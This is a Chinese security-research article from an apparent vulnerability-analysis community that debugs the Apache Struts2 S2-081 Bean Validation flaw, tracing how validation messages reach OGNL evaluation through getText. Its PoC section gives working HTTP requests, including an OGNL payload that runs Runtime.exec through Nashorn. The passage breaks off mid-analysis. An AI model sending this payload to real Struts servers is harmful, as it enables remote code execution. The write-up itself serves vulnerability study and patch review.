---
title: 调试分析Struts2 S2-081 Bean Validation RCE漏洞的OGNL求值链路与横向审计
url: https://xz.aliyun.com/news/95827
source: 先知安全技术社区
date: 2026-12-25
fetch_date: 2026-12-26T07:56:59.827766
---

# 调试分析Struts2 S2-081 Bean Validation RCE漏洞的OGNL求值链路与横向审计

[先知社区](/)[文章](/news)[视频](/course)[众测](/vuln)[赛事](/agent)[技能](/skills)[墨白](/mobai)[活动](/events)[名人堂](/hof)[积分商城](/points-mall)

[写文章](/write)

点赞

收藏

打赏

复制链接

有用收藏打赏分享

# 调试分析Struts2 S2-081 Bean Validation RCE漏洞的OGNL求值链路与横向审计

[![](https://xzfile.aliyuncs.com/2026/11/13/1708/9915eff2-645.png)idiot9](/users/165579)·2026-12-25 15:55·35 分钟·192·北京·漏洞分析

S2-081漏洞因BeanValidationInterceptor将校验消息传入getText触发OGNL求值导致RCE，官方改用getMessageTemplate修复。

# 前言

Apache Struts 2在2026 年 11 月 30 日一次公布了10个CVE（S2-079 到 S2-088），其中S2-081是Bean Validation插件的RCE：校验失败的消息里如果带着用户提交的值，这个值可能被当成表达式求值。

本文以6.12.0为例，从拦截器里的一个getText调用开始，把这个过程调试一遍，再看官方补丁切在了哪一跳，最后顺着同一个模式去检查Struts里其它的getText调用点。

本文目标：

1、说明漏洞的影响范围和触发条件
2、分析从校验消息到 OGNL 求值的完整链路
3、分析官方补丁和回归测试
4、横向检查框架内其它的getText调用点

# 1 漏洞信息

受影响版本如下：

|  |  |  |  |
| --- | --- | --- | --- |
| 版本线 | 受影响版本 | 修复版本 | 备注 |
| 2.5.x | 2.5.0～2.5.33 | 无（EOL） |  |
| 6.x | 6.0.0～6.12.0 | 6.13.0 |  |
| 7.x | 7.0.0～7.4.0 | 7.5.0 | 仅在关闭 OGNL allowlist 时受影响，allowlist 默认开启 |

<https://cwiki.apache.org/confluence/spaces/WW/pages/451980095/S2-081>

![](https://xzfile.aliyuncs.com/media/upload/picture/20261225160352-b9737be2-0039-1.png "null")

# 2 环境搭建

1、下载<https://github.com/1diot9/MyJavaSecStudy/archive/refs/heads/s2-081-lab.zip>

2、下载 Tomcat 9 的 zip（[https://archive.apache.org/dist/tomcat/tomcat-9/v9.0.125/），解压到](https://archive.apache.org/dist/tomcat/tomcat-9/v9.0.125/%EF%BC%89%EF%BC%8C%E8%A7%A3%E5%8E%8B%E5%88%B0) lab-6.12.0\tomcat，解压后是 lab-6.12.0\tomcat\apache-tomcat-9.0.x。

3、双击 lab-6.12.0\start.bat。web 服务在 8080 端口，远程调试在 5005 端口。

靶场的处理逻辑很简单，就一个页面加一个 Action。card.jsp 是唯一的输入页面：`<s:fielderror/>` 显示校验失败的错误消息，表单里 `<s:textfield>` 生成卡号输入框、`<s:submit>` 生成提交按钮，提交给 card 这个 action。

![](https://xzfile.aliyuncs.com/media/upload/picture/20261225160353-b9bdef07-0039-1.png "null")

处理请求的是 lab.CardAction，继承 ActionSupport，只有一个 cardNumber 字段，上面标了 `@LuhnCheck`，用于校验银行卡号。

![](https://xzfile.aliyuncs.com/media/upload/picture/20261225160353-b9fa966e-0039-1.png "null")

struts.xml 把 card 请求映射到它，校验失败返回 input 回到 card.jsp，错误显示在 `<s:fielderror/>` 的位置；校验通过返回 success 去 ok.jsp。

![](https://xzfile.aliyuncs.com/media/upload/picture/20261225160353-ba343568-0039-1.png "null")

环境用的是 JDK 8。5.2 节把 lab-6.12.0\s2081\pom.xml里的 struts.version 改成 6.13.0 重新构建，就是修复版。

# 3 前置知识

后面的分析分三跳：校验消息里混进用户输入（Hibernate Validator）→ 这条消息被当成国际化文本的key 去查（`getText`）→ 查不到 key，默认文本被求值（OGNL）。

## 3.1 校验消息是怎么生成的（第一跳）

Struts 2 的 Action 相当于 Spring MVC 的 Controller，请求在到达它之前要依次经过拦截器（相当于 `HandlerInterceptor`）。本文的漏洞就出在一个拦截器里：Bean Validation 插件的 `BeanValidationInterceptor`，它负责校验 Action，用的是和 Spring 里 `@Valid` 同一套的 Bean Validation 注解，实现通常也是同一个 Hibernate Validator。

和漏洞有关的是错误消息的生成方式。校验失败时，Hibernate Validator 按注解上的消息模板生成消息，写法和 Spring 项目里一样：`{min}`、`{max}` 是注解的参数，`${validatedValue}` 是 EL 表达式，表示被校验的值。本文用的 `@LuhnCheck`，默认消息模板里就带着 `${validatedValue}`，所以提交的值会原样拼进错误消息。

org/hibernate/validator/ValidationMessages.properties：

![](https://xzfile.aliyuncs.com/media/upload/picture/20261225160354-ba754bed-0039-1.png)

## 3.2 getText 是做什么的（第二跳）

Struts 2 的国际化相当于 Spring 的 `MessageSource`：按 key 到 `.properties` 资源包里查文本。查询方法是 `getText(key)`，查不到时把 key 本身当作默认文本返回，相当于 `messageSource.getMessage(key, args, key, locale)`。这个漏洞里，插件把上一步的错误消息当成 key 传给了它。

## 3.3 国际化与 TextProvider

Struts 2 的国际化基于 Java 的 `ResourceBundle`：消息写在 `.properties` 文件里，一行一条 `key=value`。查找的顺序是 Action 类同名的资源包（如 `CardAction.properties`）及其父类的，ModelDriven 的 model 对应的资源包，Action 所在包及上级包的 `package.properties`，最后是 `struts.custom.i18n.resources` 指定的全局资源包。

读消息的接口是 `TextProvider`，`ActionSupport` 实现了它，所以 Action 里可以直接调用 `getText(key)`。和本文有关的是两个行为：

1、一参的 `getText(key)` 等价于 `getText(key, key, args)`，key 同时被当作查不到时的默认消息（defaultMessage）。

2、从资源包里查到的消息和默认消息都会再经过 `TextParseUtil.translateVariables` 处理，其中的 `${...}`、`%{...}` 会被当作 OGNL 表达式求值。这样设计是为了让资源包里的消息能引用值栈上的数据。

## 3.4 校验：Struts 的机制和 Bean Validation 插件

Bean Validation是Java 的校验规范，用法是在字段上标约束注解，本文的 `@LuhnCheck` 校验的是卡号校验位。规范只定义了 `javax.validation.Validator` 接口，干活的是具体实现，最常用的是 Hibernate Validator，本文用的就是它。

调用 `validator.validate(object)`，每条没通过的约束返回一个 `ConstraintViolation`。把模板变成最终消息的过程叫插值：`{xxx}` 换成注解参数或资源包里的文本，`${xxx}` 换成对应的值——`${xxx}` 是 EL 表达式，Java EE 的另一套表达式语言，不是 OGNL。本文用到 violation 的两个方法：

* `getMessageTemplate()`：插值前的原始模板。`@LuhnCheck` 没写 message，默认是 `{org.hibernate.validator.constraints.LuhnCheck.message}`，一个资源包 key。
* `getMessage()`：插值后的最终消息。`@LuhnCheck` 的默认消息里带 `${validatedValue}`，用户提交的值就出现在这里。

模板里没有用户输入，消息里有。5.1 节的官方补丁换的正是这两者。

再看插件怎么把校验接进Struts。Struts本身不认识这些注解，中间由 Bean Validation 插件来接：它提供 `beanValidation` 拦截器（实现类 `BeanValidationInterceptor`），调用 `Validator` 校验 Action，把每条 violation 转成一条字段错误，S2-081 就出在这一步。

错误经 `ValidatorContext#addFieldError(字段名, 消息)` 挂进 Action 的 `fieldErrors`，随后的 `workflow` 拦截器看到有错误就返回 `input`，页面上的 `<s:fielderror/>` 把它显示出来——靶场页面上显示的错误就是这么来的。挂错误用的 `ValidatorContext`，本文会经过它的常用实现 `DelegatingValidatorContext`：内部持有一个 `TextProvider`，自己的 `getText` 只是转发。

插件在自己的 `struts-plugin.xml` 里定义了拦截器栈 `beanValidationDefaultStack`，`beanValidation` 排在 `params` 之后、`workflow` 之前。

![](https://xzfile.aliyuncs.com/media/upload/picture/20261225160354-bac6fbcd-0039-1.png)

## 3.5 后文出现的类

分析过程会在三个组件的类之间来回跳，先列在这里方便对照：

|  |  |  |
| --- | --- | --- |
| 类 | 所属组件 | 作用 |
| `StrutsPrepareAndExecuteFilter` | Struts 2 | 入口过滤器 |
| `BeanValidationInterceptor` | Bean Validation 插件 | `beanValidation` 拦截器，S2-081 所在的类 |
| `DefaultWorkflowInterceptor` | Struts 2 | `workflow` 拦截器 |
| `ValidatorImpl`、`ConstraintViolation` | Hibernate Validator | 校验器，校验结果 |
| `AbstractMessageInterpolator`、`ElTermResolver` | Hibernate Validator | 校验消息的插值 |
| `DelegatingValidatorContext` | Struts 2 | 校验时挂错误，提供 `getText` |
| `TextProviderSupport`、`CompositeTextProvider` | Struts 2 | `getText` 的实现 |
| `StrutsLocalizedTextProvider`、`AbstractLocalizedTextProvider` | Struts 2 | 查资源包，`findText` 的实现 |
| `TextParseUtil`、`OgnlTextParser` | Struts 2 | 解析文本里的 `${...}`、`%{...}` |
| `OgnlValueStack`、`OgnlUtil` | Struts 2 | 值栈，OGNL 求值 |

# 4 漏洞分析

## 4.1 poc

先提交一个普通的卡号：

```
POST /s2081/card HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded

cardNumber=79927398711
```

![](https://xzfile.aliyuncs.com/media/upload/picture/20261225160355-bb1eeeb2-0039-1.png "null")

`79927398711`的Luhn 校验失败，页面返回错误消息`the check digit for 79927398711 is invalid, Luhn Modulo 10 checksum failed`。提交的值原样出现在了消息里。

把值换成 `%{1+1}79927398711`：

```
POST /s2081/card HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded

cardNumber=%25%7B1%2B1%7D79927398711
```

![](https://xzfile.aliyuncs.com/media/upload/picture/20261225160356-bb751cb7-0039-1.png "null")

错误消息里的卡号变成了279927398711，也就是说%{1+1}被算成了 2。校验失败的消息被当成 OGNL 求值了。

换成执行命令的表达式：

```
POST /s2081/card HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded

cardNumber=%25%7Bnew%20jdk.nashorn.api.scripting.NashornScriptEngineFactory%28%29.getScriptEngine%28%29.createBindings%28%29.eval%28%27java.lang.Runtime.getRuntime%28%29.exec%28%22calc%22%29%27%29%7D79927398711
```

参数解码后：

```
%{new jdk.nashorn.api.scripting.NashornScriptEngineFactory().getScriptEngine().createBindings().eval('java.lang.Runtime.getRuntime().exec("calc")')}79927398711
```

服务器弹出计算器，错误消息变成 `the check digit for java.lang.ProcessImpl@xx is invalid, Luhn Modulo 10 checksum failed`。

![](https://xzfile.aliyuncs.com/media/upload/picture/20261225160356-bbe58117-0039-1.png "null")

## 4.2 第一跳：用户输入是怎么进入校验消息的

在 `lab.CardAction#setCardNumber` 打断点，发`%{1+1}` 那条 poc：

![](https://xzfile.aliyuncs.com/media/upload/picture/20261225160357-bc37b948-0039-1.png "null")

参数绑定完成后，请求进入拦截器栈。`beanValidation`拦截器在`beanValidationDefaultStack` 里排在 `params` 之后，来到`org.apache.struts.beanvalidation.validation.interceptor.BeanValidationInterceptor#doIntercept`：

![](https://xzfile.aliyuncs.com/media/upload/picture/20261225160357-bca45955-0039-1.png)

L87 拿到的 validator 是 Hibernate Validator 的实现。跟进performBeanValidation，往下看：

![](https://xzfile.aliyuncs.com/media/upload/picture/20261225160358-bd166539-0039-1.png)

L127 对 Action 做校验，L130 把校验结果交给 `addBeanValidationErrors`。先看...